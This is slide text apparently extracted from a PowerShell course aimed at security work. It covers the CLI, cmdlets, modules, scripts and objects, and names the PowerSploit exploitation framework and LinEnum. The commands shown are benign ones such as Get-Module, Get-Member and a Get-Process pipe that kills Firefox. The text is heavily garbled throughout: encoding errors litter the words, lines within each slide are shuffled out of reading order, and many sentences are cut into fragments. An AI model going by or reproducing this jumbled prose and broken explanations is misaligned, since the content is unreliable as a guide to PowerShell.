
## Slide 4 - slide4.js

**2.5 Objects**

example, we can see it contains a number of different

If we take a look at the â€œfirefoxâ€ process object for

**properties, (Name, Id, Path) to name a few.**

---

## Slide 4 - slide4.js

**2.3 Modules**

**Â (Weâ€™ll be working with these for the most**

**â€ cmdlet)**

**â€œ**

**Binary Modules**

Dynamic Modules (Created dynamically by scripts using the

**Reference:** https://docs.microsoft.com/en-us/powershell/scripting/developer/module/how-to-write-a-powershell-binary-module?view=powershell-7

**Reference:** https://docs.microsoft.com/en-us/powershell/scripting/developer/module/how-to-write-a-powershell-module-manifest?view=powershell-7

**Reference:** https://docs.microsoft.com/en-us/powershell/scripting/developer/module/how-to-write-a-powershell-script-module?view=powershell-7

**Reference:** https://msdn.microsoft.com/en-us/library/dd878337(v=vs.85).aspx

**Manifest Modules**

**New-Module**

**part)**

**Script Modules**

**There are also several different types of modules:**

---

## Slide 4 - slide4.js

**2.1 The PowerShell CLI**

**â€**

**â€œ**

**C:\\Windows\\System32\\WindowsPowerShell\\v1.0**

**directory.**

**executable itself can found in the**

**If other versions are available on**

In this case, the shortcuts are unavailable; the PowerShell

**the system, they can be found in**

**their corresponding version paths.**

---

## Slide 4 - slide4.js

**.NET Framework classes**

**2.2 Cmdlets**

**Â and provide access to system**

**Â derived from the**

**also create our own).**

**Cmdlet Base Class**

**Cmdlets are native commands in PowerShell (We can**

**function (Can be as small as a few lines of code).**

**functions.**

**Reference:** https://docs.microsoft.com/en-us/dotnet/api/system.management.automation.cmdlet?redirectedfrom=MSDN&view=powershellsdk-1.1.0

**Reference:** https://msdn.microsoft.com/en-us/library/gg145045(v=vs.110).aspx

**Instances ofÂ**

Letâ€™s first generally summarize what cmdlets are:

Light-weight PowerShell scripts that perform a single

---

## Slide 5 - slide5.js

**2.4 Scripts**

Now if we run this file while supplying the name of a file, in

this case, â€œusers.txtâ€ which contains several usernames,

**we can see what happens:**

---

## Slide 5 - slide5.js

**).**

**2.2 Cmdlets**

**Â (|).**

**cmdlets summarization continued:**

**Command**

**Reference:** https://www.petri.com/understanding-the-powershell-pipeline

**Invoke-**

**pipeline**

**then processed via aÂ**

Typically used to return output to other Cmdlets to be

Typically written in a â€œVerb-Nounâ€ file name format

**which helps us determine their function (e.g.,Â**

---

## Slide 5 - slide5.js

**\\WindowsPowerShell**

**2.1 The PowerShell CLI**

Â A note regarding 32-bit and 64-bit PowerShell executables:

**Â directory.**

**C:\\windows\\**

**convention.**

If youâ€™re operating on a 64-bit system, the location of the 64-bit

**PowerShell executable can be found in**

**system32**

**SysWOW64**

**the 32-bit version being located in the**

This can be a bit confusing considering the directory naming

**While**

---

## Slide 5 - slide5.js

**2.5 Objects**

cmdlet, we can use the â€œGet-Memberâ€ cmdlet as part of a

Each of the objects also has multiple methods that we can

**Get-Process | Get-Member â€“MemberType Method**

**pipeline command, like the following:**

**PS C:\\&gt;Â**

To get a list of methods for objects associated with a

**use to manipulate a particular object.**

---

## Slide 5 - slide5.js

**2.3.1 Get-Module**

imported modules for the current PowerShell session.

imported modules, we can use the â€œGet-Moduleâ€ cmdlet. In

Modules are typically â€œimportedâ€ into the current

PowerShell session. To obtain a list of all currently

**PS C:\\&gt; Get-Module**

**the example below, we can see all of the currently**

---

## Slide 6 - slide6.js

**2.5 Objects**

**â€œGet-Processâ€ objects.**

methods for associated objects, as can be seen below for the

The â€œGet-Memberâ€ cmdlet will give us an idea of all of the

---

## Slide 6 - slide6.js

**2.2 Cmdlets**

be discovered through the Get-Help cmdlet as weâ€™ve

Every cmdlet has its own set of parameters which can

**IMPORTANT:**

**It should be noted that most cmdlets, by default,**

**limited set of information or â€œColumns.â€**

**seen previously.**

**when run without other parameters will return a**

---

## Slide 6 - slide6.js

**[Environment]::Is64BitProcess**

**2.1 The PowerShell CLI**

32-bit or 64-bit PowerShell environment from the CLI with

**Â A note regarding 32-bit and 64-bit PowerShell**

**â€ if the current PowerShell**

**executables:**

Nonetheless, we can determine whether weâ€™re running in a

**process is 64-bit:**

**PS C:\\&gt;Â**

**the following command:**

**True**

**Which should return â€œ**

---

## Slide 6 - slide6.js

**2.3.1 Get-Module**

â€œ-ListAvailableâ€ parameter, which returns a long list of available

**-ListAvailable**

**modules.**

**PS C:\\&gt; Get-ModuleÂ**

We can also list all modules available to us for importing with the

---

## Slide 6 - slide6.js

**2.4 Scripts**

If we run the script without arguments, PowerShell will ask

**the parameter function in our script:**

us for the file, since â€œmandatory=$trueâ€ has been set for

---

## Slide 7 - slide7.js

**2.1 The PowerShell CLI**

**A note regarding 32-bit and 64-bit PowerShell**

**C:\\Windows\\System32\\WindowsPowerShell\\***

**executables:**

**location of**

On a 32-bit system, the executable will be in its usual

---

## Slide 7 - slide7.js

**2.3.1 Get-Module**

**-ListAvailable**

**PS C:\\&gt; Get-ModuleÃ‚Â**

---

## Slide 7 - slide7.js

**2.4 Scripts**

At which point, we provide our file name, and the script

**users.txt file.**

works as intended, returning to us the contents of the

---

## Slide 7 - slide7.js

**2.2 Cmdlets**

**and â€œNameâ€.**

columns named â€œMode,â€ â€œLastWriteTime,â€ â€œLengthâ€

For example, just running the â€œGet-ChildItemâ€ cmdlet

without any other arguments or options, returns four

---

## Slide 7 - slide7.js

**2.5 Objects**

methods that might be of interest to us for the â€œGet-

Processâ€ objects might be, â€œKill,â€ or â€œStart,â€ which we could

**use to Kill, or Start processes.**

**We can see from the previous output, that several**

---

## Slide 8 - slide8.js

**2.3.2 Import-Module**

**â€œImport-Moduleâ€ cmdlet, as follows:**

**As weâ€™ve mentioned, modules that we want to use,**

**Reference:** https://github.com/rebootuser/LinEnum

**PowerShell session. This, can be done with the**

**PS C:\\&gt; Import-Module .\\module.psm1**

**will first need to be imported into our current**

---

## Slide 8 - slide8.js

**1.**

**2.**

**2.5 Objects**

**3.**

And weâ€™ve decided that the â€œKillâ€ method is the method

**Process | Get-Memberâ€ cmdlet and pipeline.**

**Processâ€ cmdlet.**

**So far:**

weâ€™d like to manipulate in some way using the â€œGet-

weâ€™d like to use for that process (as an example).

Weâ€™ve determined the methods that are available for use

Weâ€™ve identified an object (in this case, a process â€œfirefoxâ€)

with the objects that were returned by using the â€œGet-

---

## Slide 8 - slide8.js

**$file=â€œusers.txtâ€**

**2.4 Scripts**

Â â€œ$fileâ€ for our users.txt file, and then call the â€œGet-

Alternatively, in regard to the example on the previous slide,

Contentâ€ script against our variable, directly from the shell:

**Get-Content $file**

**PS C:\\Users\\user\\Desktop&gt;Â**

rather than writing a .ps1 script file, we could also just create a

**variable**

---

## Slide 8 - slide8.js

**| Format-List ***

**2.2 Cmdlets**

**a cmdlet to the â€œFormat-**

**Â in a different**

**all**

**But by piping the output of**

**columns and names as**

**Reference:** https://technet.microsoft.com/en-us/library/hh750381.aspx

**itsÂ**

**-like format,**

**list**

**Listâ€ cmdlet, rather than**

**named**

**objects**

**properties associated with**

**PS C:\\&gt; Get-ChildItemÂ**

**seen in the previous slide,**

**we can returnÂ**

---

## Slide 8 - slide8.js

**2.1 The PowerShell CLI**

**Administrator user as this will give**

**Administrator.â€**

**as a Lower-Privileged user.**

**Executable and select â€œRun As**

**launch PowerShell as the**

**us access to functions which we**

**We can right-click on the Shortcut or**

**When possible, we should try and**

**would be otherwise unable to access**

---

## Slide 9 - slide9.js

**2.5 Objects**

Â Our command would like the below, which effectively kills

â€œGet-Processâ€ cmdlet, along with the â€œ-Nameâ€ parameter

**any Firefox processes:**

for the â€œfirefoxâ€ process, and pipe that to the â€œKillâ€ method

**Get-Process â€“Name â€œfirefoxâ€ | Kill**

**PS C:\\&gt;Â**

The next step is straightforward. We can simply call the

**we identified using the â€œGet-Memberâ€ cmdlet.**

---

## Slide 9 - slide9.js

**2.4.1 Loop Statements**

As we saw with a previous example of the â€œForEach-

**can utilize for different tasks.**

conduct port scans which we will cover in this section.

Objectâ€ cmdlet, we can use loop statements to iterate

PowerShell supports several â€œloop statementsâ€ which we

through files, PowerShell object collections, and even

---

## Slide 9 - slide9.js

**2.2 Cmdlets**

**Â whether in list format or the default**

column format are important, as we can use those to

**filter the output of cmdlet objects for specific**

**names**

**properties, as weâ€™ll see shortly.**

**TheseÂ**

---

## Slide 9 - slide9.js

**2.1 The PowerShell CLI**

**all of the steps will be similar for Windows 7 and**

**Although our examples are shown on Windows 10,**

**NOTE:**

**other versions of Windows, unless otherwise noted.**

---

## Slide 9 - slide9.js

**2.3.2 Import-Module**

**â€, and**

and we can simply then execute the cmdlets that are part

As an example, letâ€™s take a quick look at the popular

cmdlets and other components become available to us,

how we would go about importing all of its functionality

**Reference:** https://github.com/PowerShellMafia/PowerSploit

**into our current PowerShell session.**

**of the module.**

Once we import a PowerShell module, all of its various

**PowerShell exploitation framework â€œ**

**PowerSploit**

---

